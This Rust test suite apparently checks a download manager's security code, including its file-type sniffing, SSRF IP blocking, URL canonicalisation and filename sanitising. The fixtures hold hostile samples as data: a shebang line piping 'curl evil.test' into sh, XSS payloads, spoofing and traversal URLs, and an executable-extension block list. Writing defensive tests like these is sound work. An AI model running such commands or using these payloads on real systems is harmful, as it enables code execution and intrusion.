//! Adversarial security regression test suite for `vortex-domain` (`R1-T05`: `C1-062`..`C1-069`).
//!
//! Covers:
//! - `C1-062`: 56 high-risk executable extensions, 4 KiB UTF-16/UTF-8 magic sniffer, XML SVG XSS,
//!   OLE2/CAB/Mach-O/shebang/polyglot masquerades, ADS/trailing-dot/space & triple extensions
//! - `C1-063`: RFC 6890 + NAT64/SIIT/6to4/Teredo/Site-Local/IANA SSRF IP classifier
//! - `C1-064`: PSL `eTLD+1` cross-origin checks, IP literal comparison, backslash/scheme/IPv6 guards
//! - `C1-065`: `CanonicalUrl` / `ftps://` shadow normalization, CTL/userinfo/`:0` rejection, `OriginKey`
//! - `C1-066`: `FilenameSanitizer` 200B/180-UTF16 collision bounds, console devices, invisible Unicode
//! - `C1-067`: `UrlCanonicalizer` trailing dots, GitHub port/query preservation, Dropbox depth, traversal
//! - `C1-068`: `ClipboardUrlClassifier` stack `%`-decoded compound extensions, `YouTube` `/embed`/`/live`,
//!   parsed IP/domain host exclusions, and `ftps://` numeric IP obfuscation rejection
//! - `C1-069`: Adversarial Unicode & boundary property tests.

#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing,
    clippy::too_many_lines
)]

use core::net::IpAddr;
use std::path::Path;

use proptest::prelude::*;
use vortex_domain::{
    CanonicalUrl, ClipboardClassifierPolicy, ClipboardMediaKind, ClipboardUrlClassifier,
    ClipboardUrlMatch, ContentSecurityInspector, DEFAULT_FALLBACK_FILENAME, FilenameSanitizer,
    HIGH_RISK_EXECUTABLE_EXTENSIONS, MAGIC_SNIFF_WINDOW_BYTES, MAX_COLLISION_PROBES,
    MAX_FILENAME_BYTES, MAX_FILENAME_UTF16_UNITS, MAX_URL_BYTES, OriginKey, RiskLevel,
    SecurityWarningKind, UrlCanonicalizer, extract_url_host, is_cross_origin_host,
    is_forbidden_ssrf_ip, is_high_risk_executable_extension, registrable_domain,
};
use vortex_error::ErrorCode;

fn encode_utf16_le(text: &str) -> Vec<u8> {
    let mut out = Vec::with_capacity(text.len() * 2);
    for unit in text.encode_utf16() {
        out.extend_from_slice(&unit.to_le_bytes());
    }
    out
}

#[test]
fn magic_sniffer_detects_padded_utf16_html_xml_svg_scripts_msi_cab_masquerade_and_triple_extensions()
 {
    // 0. All 56 canonical high-risk Windows execution extensions + ADS/trailing-dot evasion.
    let expected_56 = [
        "appinstaller",
        "application",
        "appref-ms",
        "appx",
        "appxbundle",
        "bat",
        "cab",
        "chm",
        "cmd",
        "com",
        "cpl",
        "deskthemepack",
        "diagcab",
        "dll",
        "docm",
        "dotm",
        "exe",
        "hta",
        "img",
        "inf",
        "iso",
        "jar",
        "js",
        "jse",
        "library-ms",
        "lnk",
        "msc",
        "msi",
        "msix",
        "msixbundle",
        "msp",
        "msu",
        "one",
        "pif",
        "pptm",
        "ps1",
        "psd1",
        "psm1",
        "reg",
        "scf",
        "scr",
        "sct",
        "search-ms",
        "settingcontent-ms",
        "sys",
        "url",
        "vbe",
        "vbs",
        "vhd",
        "vhdx",
        "website",
        "wsc",
        "wsf",
        "wsh",
        "xll",
        "xlsm",
    ];
    assert_eq!(expected_56.len(), 56);
    assert_eq!(HIGH_RISK_EXECUTABLE_EXTENSIONS.len(), 56);
    assert_eq!(HIGH_RISK_EXECUTABLE_EXTENSIONS, &expected_56);
    assert_eq!(MAGIC_SNIFF_WINDOW_BYTES, 4_096);
    for pair in HIGH_RISK_EXECUTABLE_EXTENSIONS.windows(2) {
        assert!(
            pair[0] < pair[1],
            "56-ext list must be strictly sorted/unique"
        );
    }
    for ext in expected_56 {
        assert!(
            is_high_risk_executable_extension(&format!("sample.{ext}")),
            "expected `.{ext}` to be high-risk executable"
        );
        assert!(
            is_high_risk_executable_extension(&format!("sample.{ext}...  ")),
            "expected trailing-dot/space `.{ext}` to be high-risk executable"
        );
        assert!(
            is_high_risk_executable_extension(&format!("sample.{ext}:Zone.Identifier")),
            "expected NTFS ADS `.{ext}:stream` to be high-risk executable"
        );
    }

    // 1. 1,024 spaces + UTF-16LE BOM + UTF-16LE `<body><script>` named `doc.pdf`
    let mut padded_utf16_html = vec![b' '; 1_024];
    padded_utf16_html.extend_from_slice(&[0xFF, 0xFE]);
    padded_utf16_html.extend_from_slice(&encode_utf16_le("<body><script>alert(1)</script></body>"));
    let html_res = ContentSecurityInspector::inspect(
        "doc.pdf",
        Some("application/pdf"),
        "https://cdn.example.org/doc.pdf",
        None,
        &padded_utf16_html,
    );
    assert!(html_res.warnings.contains(&SecurityWarningKind::HtmlTrap));
    assert_eq!(html_res.detected_signature.as_deref(), Some("HTML"));
    assert!(html_res.block_auto_start);
    assert!(html_res.block_enter_shortcut);

    // 2. 900-byte XML preamble + namespaced SVG with space-padded event handler
    let mut padded_svg = String::from("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!-- ");
    padded_svg.push_str(&"x".repeat(900));
    padded_svg.push_str(" -->\n<svg:svg><rect onload =\"alert(1)\"/></svg:svg>");
    let svg_res = ContentSecurityInspector::inspect(
        "icon.svg",
        Some("image/svg+xml"),
        "https://cdn.example.org/icon.svg",
        None,
        padded_svg.as_bytes(),
    );
    assert_eq!(svg_res.risk_level, RiskLevel::Danger);
    assert_eq!(svg_res.detected_signature.as_deref(), Some("SVG_SCRIPT"));
    assert!(
        svg_res
            .warnings
            .contains(&SecurityWarningKind::WeaponizedScriptOrShortcut)
    );
    assert!(svg_res.block_enter_shortcut);

    // 3. CompoundMsi & CabArchive masquerading as `Movie.mp4`
    let msi_magic = [0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1, 0x00, 0x00];
    let msi_res = ContentSecurityInspector::inspect(
        "Movie.mp4",
        Some("video/mp4"),
        "https://cdn.example.org/Movie.mp4",
        None,
        &msi_magic,
    );
    assert_eq!(msi_res.risk_level, RiskLevel::Danger);
    assert!(
        msi_res
            .warnings
            .contains(&SecurityWarningKind::ExecutableMasquerade)
    );
    assert!(msi_res.block_enter_shortcut);

    let cab_res = ContentSecurityInspector::inspect(
        "Movie.mp4",
        Some("video/mp4"),
        "https://cdn.example.org/Movie.mp4",
        None,
        b"MSCF\x00\x00\x00\x00",
    );
    assert_eq!(cab_res.risk_level, RiskLevel::Danger);
    assert!(
        cab_res
            .warnings
            .contains(&SecurityWarningKind::ExecutableMasquerade)
    );
    assert!(cab_res.block_enter_shortcut);

    // 4. Extensionless PE / ELF / Mach-O / shebang payloads named `payload`
    for (label, bytes) in [
        ("PE", b"MZ\x90\x00\x03\x00".as_slice()),
        ("ELF", &[0x7F, b'E', b'L', b'F', 0x02, 0x01]),
        ("Mach-O", &[0xCF, 0xFA, 0xED, 0xFE, 0x07, 0x00]),
        ("Shebang", b"#!/bin/sh\ncurl evil.test | sh\n"),
    ] {
        let extless = ContentSecurityInspector::inspect(
            "payload",
            Some("application/octet-stream"),
            "https://cdn.example.org/payload",
            None,
            bytes,
        );
        assert_eq!(
            extless.risk_level,
            RiskLevel::Danger,
            "{label} extensionless payload must be Danger"
        );
        assert!(
            extless
                .warnings
                .contains(&SecurityWarningKind::ExecutableMasquerade),
            "{label} extensionless payload must flag ExecutableMasquerade"
        );
        assert!(extless.block_enter_shortcut);
    }

    // 4b. Polyglot PNG carrying embedded `<script>` must NEVER be VerifiedMatch
    let polyglot_png = b"\x89PNG\r\n\x1A\n\x00\x00\x00\x0DIHDR<html><script>alert(1)</script>";
    let poly_res = ContentSecurityInspector::inspect(
        "avatar.png",
        Some("image/png"),
        "https://cdn.example.org/avatar.png",
        None,
        polyglot_png,
    );
    assert_ne!(poly_res.risk_level, RiskLevel::VerifiedMatch);
    assert!(poly_res.block_auto_start);

    // 5. Space-padded, triple, and compound double-extension lures
    for lure in [
        "Invoice.pdf .exe",
        "Movie.mp4.2026.msc",
        "archive.tar.gz.exe",
    ] {
        let res = ContentSecurityInspector::inspect(
            lure,
            Some("application/octet-stream"),
            "https://drop.example.org/file",
            None,
            &[],
        );
        assert_eq!(res.risk_level, RiskLevel::Danger, "lure={lure}");
        assert!(
            res.warnings
                .contains(&SecurityWarningKind::ExecutableMasquerade),
            "lure={lure}"
        );
        assert!(
            res.warnings
                .contains(&SecurityWarningKind::HighRiskExecutable),
            "lure={lure}"
        );
        assert!(res.block_enter_shortcut, "lure={lure}");
    }
}

#[test]
fn ssrf_ip_classifier_blocks_nat64_siit_6to4_teredo_site_local_and_iana_special_ranges() {
    let forbidden = [
        "64:ff9b::127.0.0.1",
        "64:ff9b::169.254.169.254",
        "64:ff9b:1::10.0.0.1",
        "::ffff:0:127.0.0.1",
        "::ffff:0:169.254.169.254",
        "2002:7f00:0001::1",
        "2002:a9fe:a9fe::1",
        "2001:0000:4136:e378:8000:63bf:3fff:fdd2",
        "fec0::1",
        "2001:db8::1",
        "3fff::1",
        "2001:2::1",
        "100::1",
        "::93.184.216.34",
        "192.0.0.1",
        "192.88.99.1",
    ];
    for raw in forbidden {
        let ip: IpAddr = raw.parse().unwrap();
        assert!(is_forbidden_ssrf_ip(ip), "expected SSRF block for {raw}");
    }

    for public in ["93.184.216.34", "2606:2800:220:1:248:1893:25c8:1946"] {
        let ip: IpAddr = public.parse().unwrap();
        assert!(
            !is_forbidden_ssrf_ip(ip),
            "expected public allow for {public}"
        );
    }
}

#[test]
fn psl_cross_origin_classifier_blocks_backslash_spoofing_uppercase_schemes_and_cc_tld_collisions() {
    assert_eq!(
        extract_url_host("https://evil.example\\@trusted.example/drop.exe"),
        None
    );
    assert_eq!(
        extract_url_host("HTTPS://Evil.Example./a.exe").as_deref(),
        Some("evil.example")
    );
    assert_eq!(
        extract_url_host("ftps://Files.Example.com/a.zip").as_deref(),
        Some("files.example.com")
    );
    assert_eq!(extract_url_host("http://[::1/a"), None);

    assert!(is_cross_origin_host("bank.co.uk", "ads.co.uk"));
    assert!(is_cross_origin_host("u1.github.io", "u2.github.io"));
    assert!(is_cross_origin_host(
        "a.s3.amazonaws.com",
        "b.s3.amazonaws.com"
    ));
    assert!(is_cross_origin_host("site-a.com.eg", "site-b.com.eg"));
    assert!(is_cross_origin_host("198.51.100.1", "203.0.100.1"));
    assert!(!is_cross_origin_host(
        "sub1.example.co.uk",
        "sub2.example.co.uk"
    ));
    assert!(!is_cross_origin_host("sub.example.com.", "example.com"));
    assert!(!is_cross_origin_host(
        "münchen.example",
        "xn--mnchen-3ya.example"
    ));
}

#[test]
fn canonical_url_validator_normalizes_ftps_blocks_ctl_userinfo_port_zero_and_trailing_dot_drift() {
    let exts = vec!["zip".to_owned()];
    let excluded: Vec<String> = Vec::new();
    let policy = ClipboardClassifierPolicy {
        capture_extensions: &exts,
        excluded_hosts: &excluded,
    };

    for obfuscated_ftps in [
        "ftps://127.1/a.zip",
        "ftps://0x7f000001/a.zip",
        "ftps://0177.0.0.1/a.zip",
    ] {
        assert_eq!(
            ClipboardUrlClassifier::classify(obfuscated_ftps, policy),
            ClipboardUrlMatch::Ignore,
            "obfuscated loopback {obfuscated_ftps} must be rejected"
        );
    }

    for invalid_download in [
        "https://example.com/\r\nfoo",
        "https://example.com/\tfoo",
        "https://example.com:0/a.zip",
        "https://evil.example\\@trusted.example/a.zip",
    ] {
        let err = FilenameSanitizer::validate_download_url(invalid_download).unwrap_err();
        assert_eq!(
            err.code(),
            ErrorCode::SecPolicyViolation,
            "invalid URL {invalid_download}"
        );
    }

    let userinfo_err =
        FilenameSanitizer::validate_http_url("https://trusted.com@evil.example/p").unwrap_err();
    assert_eq!(userinfo_err.code(), ErrorCode::SecPolicyViolation);

    assert_eq!(
        FilenameSanitizer::origin_key_from_url("https://cdn.example.com/a").as_deref(),
        Some("https://cdn.example.com:443")
    );
    assert_eq!(
        FilenameSanitizer::origin_key_from_url("https://cdn.example.com./a").as_deref(),
        Some("https://cdn.example.com:443")
    );
    assert_eq!(
        FilenameSanitizer::origin_key_from_url("ftps://files.example.org/a.zip").as_deref(),
        Some("ftps://files.example.org:990")
    );
}

#[test]
fn filename_sanitizer_enforces_200b_collision_bound_console_devices_and_invisible_unicode_guards() {
    // 1. 200-byte `.iso` collision across 1..=65 collisions + UUIDv7 fallback
    let long_iso = format!("{}.iso", "a".repeat(196));
    assert_eq!(long_iso.len(), MAX_FILENAME_BYTES);
    let mut probes = 0_u32;
    let resolved = FilenameSanitizer::resolve_collision(&long_iso, |cand| {
        probes += 1;
        assert!(
            cand.len() <= MAX_FILENAME_BYTES,
            "candidate exceeded 200B: {} bytes",
            cand.len()
        );
        assert!(
            Path::new(cand)
                .extension()
                .is_some_and(|ext| ext.eq_ignore_ascii_case("iso")),
            "candidate lost .iso: {cand}"
        );
        true
    });
    assert!(
        probes <= 64,
        "expected <= 64 collision probes, got {probes}"
    );
    assert!(
        resolved.len() <= MAX_FILENAME_BYTES,
        "UUID fallback exceeded 200B: {} bytes",
        resolved.len()
    );
    assert!(
        resolved.len() + ".vortex.meta".len() <= 212,
        "sidecar name exceeded 212B"
    );
    assert!(
        Path::new(&resolved)
            .extension()
            .is_some_and(|ext| ext.eq_ignore_ascii_case("iso")),
        "UUID fallback lost .iso: {resolved}"
    );

    // 2. Console devices, trailing `..` traversal, and invisible Unicode U+2060 / Tags
    assert_eq!(
        FilenameSanitizer::sanitize_untrusted("CONIN$.txt"),
        "_CONIN$.txt"
    );
    assert_eq!(FilenameSanitizer::sanitize_untrusted("CONOUT$"), "_CONOUT$");
    assert_eq!(FilenameSanitizer::sanitize_untrusted("CLOCK$"), "_CLOCK$");
    assert_eq!(
        FilenameSanitizer::sanitize_untrusted("../../Windows/System32/.."),
        DEFAULT_FALLBACK_FILENAME
    );
    assert!(FilenameSanitizer::contains_bidi_or_spoofing_chars(
        "report.exe.\u{2060}"
    ));
    assert!(FilenameSanitizer::contains_bidi_or_spoofing_chars(
        "a\u{00AD}b\u{034F}c\u{180E}d\u{E0041}"
    ));
    assert_eq!(
        FilenameSanitizer::sanitize_untrusted("report.exe.\u{2060}"),
        "report.exe"
    );

    // 3. Percent-encoded slash traversal in `filename_from_url`
    let encoded_url =
        FilenameSanitizer::validate_download_url("https://ex.test/dir%2F..%2Fevil.exe").unwrap();
    assert_eq!(
        FilenameSanitizer::filename_from_url(&encoded_url),
        "evil.exe"
    );

    // 4. `validate_strict_filename` & `safe_join` fail closed (never silently mutate)
    for bad in [
        "CON.txt",
        "CONIN$.txt",
        "invoice_\u{202E}fdp.exe",
        "report.exe.\u{2060}",
        "trailing.pdf ",
        "bad<name>.txt",
    ] {
        assert_eq!(
            FilenameSanitizer::validate_strict_filename(bad)
                .unwrap_err()
                .code(),
            ErrorCode::SecPolicyViolation,
            "validate_strict_filename must reject {bad:?}"
        );
        assert!(
            FilenameSanitizer::safe_join(Path::new("D:/Downloads"), bad).is_err(),
            "safe_join must reject {bad:?}"
        );
    }
}

#[test]
fn url_canonicalizer_strips_trailing_dots_preserves_github_port_query_and_enforces_dropbox_depth() {
    // Trailing dot normalized
    let gh_dot = UrlCanonicalizer::canonicalize(
        "https://github.com./vortex/releases/blob/main/dist/vortex.zip",
    );
    assert!(gh_dot.transformed);
    assert_eq!(
        gh_dot.resolved_url,
        "https://raw.githubusercontent.com/vortex/releases/main/dist/vortex.zip"
    );

    // GitHub private token query & non-default port preserved
    let gh_tok = UrlCanonicalizer::canonicalize(
        "https://github.com:8443/org/repo/blob/main/asset.bin?token=TOK_123",
    );
    assert!(gh_tok.transformed);
    assert_eq!(
        gh_tok.resolved_url,
        "https://raw.githubusercontent.com:8443/org/repo/main/asset.bin?token=TOK_123"
    );

    // Dropbox enforces file depth (`/s/<id>/<file>` and `/scl/fi/<id>/<file>` only)
    let db_folder = UrlCanonicalizer::canonicalize("https://www.dropbox.com/sh/folder123?dl=0");
    assert!(!db_folder.transformed);
    let db_shallow = UrlCanonicalizer::canonicalize("https://www.dropbox.com/s/onlyid?dl=0");
    assert!(!db_shallow.transformed);
    let db_scl = UrlCanonicalizer::canonicalize(
        "https://www.dropbox.com./scl/fi/id123/archive.zip?rlkey=abc&dl=0",
    );
    assert!(db_scl.transformed);
    assert!(db_scl.resolved_url.contains("dl=1"));
    assert!(db_scl.resolved_url.contains("rlkey=abc"));

    // Traversal / backslash / credential tricks never rewrite
    for hostile in [
        "https://pixeldrain.com/u/..",
        "https://github.com/org/repo/blob/main/../../etc/passwd",
        "https://github.com\\@evil.test/org/repo/blob/main/a.zip",
        "https://user:pass@github.com/org/repo/blob/main/a.zip",
    ] {
        let res = UrlCanonicalizer::canonicalize(hostile);
        assert!(!res.transformed, "must not transform hostile URL {hostile}");
    }
}

#[test]
fn clipboard_classifier_handles_percent_encoded_compound_extensions_youtube_embed_live_and_parsed_exclusions()
 {
    let exts = vec![
        "iso".to_owned(),
        "tar.gz".to_owned(),
        "tar.zst".to_owned(),
        "7z.001".to_owned(),
        "zip".to_owned(),
    ];
    let excluded = vec!["2606:4700::1".to_owned(), "blocked.example.com".to_owned()];
    let policy = ClipboardClassifierPolicy {
        capture_extensions: &exts,
        excluded_hosts: &excluded,
    };

    // Compound extensions
    assert_eq!(
        ClipboardUrlClassifier::classify("https://cdn.example.com/releases/app.tar.gz", policy),
        ClipboardUrlMatch::DirectFile {
            url: "https://cdn.example.com/releases/app.tar.gz".to_owned(),
            suggested_filename: "app.tar.gz".to_owned(),
            extension: Some("tar.gz".to_owned()),
        }
    );
    assert_eq!(
        ClipboardUrlClassifier::classify("https://cdn.example.com/releases/app.tar.zst", policy),
        ClipboardUrlMatch::DirectFile {
            url: "https://cdn.example.com/releases/app.tar.zst".to_owned(),
            suggested_filename: "app.tar.zst".to_owned(),
            extension: Some("tar.zst".to_owned()),
        }
    );
    assert_eq!(
        ClipboardUrlClassifier::classify("https://cdn.example.com/releases/pack.7z.001", policy),
        ClipboardUrlMatch::DirectFile {
            url: "https://cdn.example.com/releases/pack.7z.001".to_owned(),
            suggested_filename: "pack.7z.001".to_owned(),
            extension: Some("7z.001".to_owned()),
        }
    );

    // Percent-encoded dot in extension
    assert_eq!(
        ClipboardUrlClassifier::classify("https://cdn.example.com/release%2Eiso", policy),
        ClipboardUrlMatch::DirectFile {
            url: "https://cdn.example.com/release%2Eiso".to_owned(),
            suggested_filename: "release.iso".to_owned(),
            extension: Some("iso".to_owned()),
        }
    );

    // YouTube `/embed/<id>` and `/live/<id>`
    assert_eq!(
        ClipboardUrlClassifier::classify("https://www.youtube.com/embed/dQw4w9WgXcQ", policy),
        ClipboardUrlMatch::MediaUrl {
            url: "https://www.youtube.com/embed/dQw4w9WgXcQ".to_owned(),
            media_kind: ClipboardMediaKind::YoutubeVideo,
        }
    );
    assert_eq!(
        ClipboardUrlClassifier::classify("https://www.youtube.com/live/dQw4w9WgXcQ?si=1", policy),
        ClipboardUrlMatch::MediaUrl {
            url: "https://www.youtube.com/live/dQw4w9WgXcQ?si=1".to_owned(),
            media_kind: ClipboardMediaKind::YoutubeVideo,
        }
    );

    // Parsed IPv6 exclusion matches uncompressed equivalent
    assert_eq!(
        ClipboardUrlClassifier::classify("https://[2606:4700:0:0::1]/release.zip", policy),
        ClipboardUrlMatch::Ignore
    );
}

#[test]
fn canonical_url_origin_key_and_bounded_collision_direct_contracts() {
    // Direct CanonicalUrl & OriginKey checks (C1-065)
    let ftps_hex = CanonicalUrl::parse_download("ftps://0x7f000001/a.zip", false).unwrap();
    assert_eq!(ftps_hex.host_ip(), Some("127.0.0.1".parse().unwrap()));
    assert!(is_forbidden_ssrf_ip(ftps_hex.host_ip().unwrap()));
    assert_eq!(ftps_hex.origin_key().as_str(), "ftps://127.0.0.1:990");

    // Explicit `:443` on `ftps://` is preserved cleanly across shadow parse
    let ftps_443 =
        CanonicalUrl::parse_download("ftps://files.example.org:443/a.zip", false).unwrap();
    assert_eq!(ftps_443.url().port(), Some(443));
    assert_eq!(
        ftps_443.origin_key().as_str(),
        "ftps://files.example.org:443"
    );

    // Oversized URL (> 8,192 bytes) rejected
    let huge = format!("https://example.com/{}", "a".repeat(MAX_URL_BYTES));
    assert_eq!(
        CanonicalUrl::parse_download(&huge, false)
            .unwrap_err()
            .code(),
        ErrorCode::SecPolicyViolation
    );

    // OriginKey trailing-dot parity + serde strict validation
    let o1 = OriginKey::from_url("https://cdn.example.com/a").unwrap();
    let o2 = OriginKey::from_url("https://cdn.example.com./a").unwrap();
    assert_eq!(o1, o2);
    assert_eq!(o1.as_str(), "https://cdn.example.com:443");
    assert!(serde_json::from_str::<OriginKey>("\"https://cdn.example.com:443\"").is_ok());
    assert!(serde_json::from_str::<OriginKey>("\"https://cdn.example.com/path\"").is_err());

    // Direct `resolve_collision_bounded` & UTF-16 cap checks (C1-066)
    let long_iso = format!("{}.iso", "a".repeat(196));
    let mut probes = 0_u32;
    let fallback =
        FilenameSanitizer::resolve_collision_bounded(&long_iso, MAX_COLLISION_PROBES, |cand| {
            probes += 1;
            assert!(cand.len() <= MAX_FILENAME_BYTES);
            assert!(cand.encode_utf16().count() <= MAX_FILENAME_UTF16_UNITS);
            assert!(
                Path::new(cand)
                    .extension()
                    .is_some_and(|ext| ext.eq_ignore_ascii_case("iso"))
            );
            true
        });
    assert_eq!(probes, MAX_COLLISION_PROBES);
    assert!(fallback.len() <= MAX_FILENAME_BYTES);
    assert!(fallback.encode_utf16().count() <= MAX_FILENAME_UTF16_UNITS);
    assert!(
        Path::new(&fallback)
            .extension()
            .is_some_and(|ext| ext.eq_ignore_ascii_case("iso"))
    );

    // Direct PSL registrable_domain check + UTF-16BE / SVG entity / VHDX / REG checks
    assert_eq!(
        registrable_domain("a.b.example.co.uk").as_deref(),
        Some("example.co.uk")
    );
    assert_eq!(registrable_domain("198.51.100.1"), None);

    let mut utf16be_html = vec![0xFE, 0xFF];
    for unit in "<html><meta http-equiv=\"refresh\"></html>".encode_utf16() {
        utf16be_html.extend_from_slice(&unit.to_be_bytes());
    }
    let be_res = ContentSecurityInspector::inspect(
        "archive.zip",
        None,
        "https://cdn.example.org/archive.zip",
        None,
        &utf16be_html,
    );
    assert!(be_res.warnings.contains(&SecurityWarningKind::HtmlTrap));
    assert!(be_res.block_enter_shortcut);

    let entity_svg =
        b"<svg xmlns=\"http://www.w3.org/2000/svg\"><a href=\"&#x6a;avascript:alert(1)\"/></svg>";
    let ent_res = ContentSecurityInspector::inspect(
        "badge.svg",
        Some("image/svg+xml"),
        "https://cdn.example.org/badge.svg",
        None,
        entity_svg,
    );
    assert_eq!(ent_res.risk_level, RiskLevel::Danger);
    assert_eq!(ent_res.detected_signature.as_deref(), Some("SVG_SCRIPT"));

    let benign_svg =
        b"<svg version=\"1.1\" xmlns=\"http://www.w3.org/2000/svg\"><circle cx=\"5\" cy=\"5\" r=\"4\"/></svg>";
    let benign_res = ContentSecurityInspector::inspect(
        "icon.svg",
        Some("image/svg+xml"),
        "https://cdn.example.org/icon.svg",
        None,
        benign_svg,
    );
    assert_eq!(benign_res.risk_level, RiskLevel::Safe);
}

proptest! {
    #[test]
    fn proptest_magic_sniffer_never_panics_on_arbitrary_bytes_or_utf8_boundaries(
        bytes in proptest::collection::vec(any::<u8>(), 0..5_000),
        name in "[\\PC\\s\\u{00AD}\\u{202E}\\u{2060}]{0,260}"
    ) {
        let assessment = ContentSecurityInspector::inspect(
            &name,
            Some("application/octet-stream"),
            "https://cdn.example.org/file",
            Some("https://site.example.org/page"),
            &bytes,
        );
        if assessment.risk_level == RiskLevel::Danger {
            prop_assert!(assessment.block_auto_start);
            prop_assert!(assessment.block_enter_shortcut);
        }
    }

    #[test]
    fn proptest_collision_resolution_always_stays_within_byte_and_utf16_limits(
        raw in "[a-zA-Z0-9\u{0627}\u{1F600}. _-]{0,300}",
        collide_count in 0_u32..70_u32
    ) {
        let clean = FilenameSanitizer::sanitize_untrusted(&raw);
        let mut seen = 0_u32;
        let resolved = FilenameSanitizer::resolve_collision(&clean, |_| {
            if seen < collide_count {
                seen += 1;
                true
            } else {
                false
            }
        });
        prop_assert!(seen <= MAX_COLLISION_PROBES);
        prop_assert!(resolved.len() <= MAX_FILENAME_BYTES);
        prop_assert!(resolved.encode_utf16().count() <= MAX_FILENAME_UTF16_UNITS);
        prop_assert!(FilenameSanitizer::validate_strict_filename(&resolved).is_ok());
    }
}
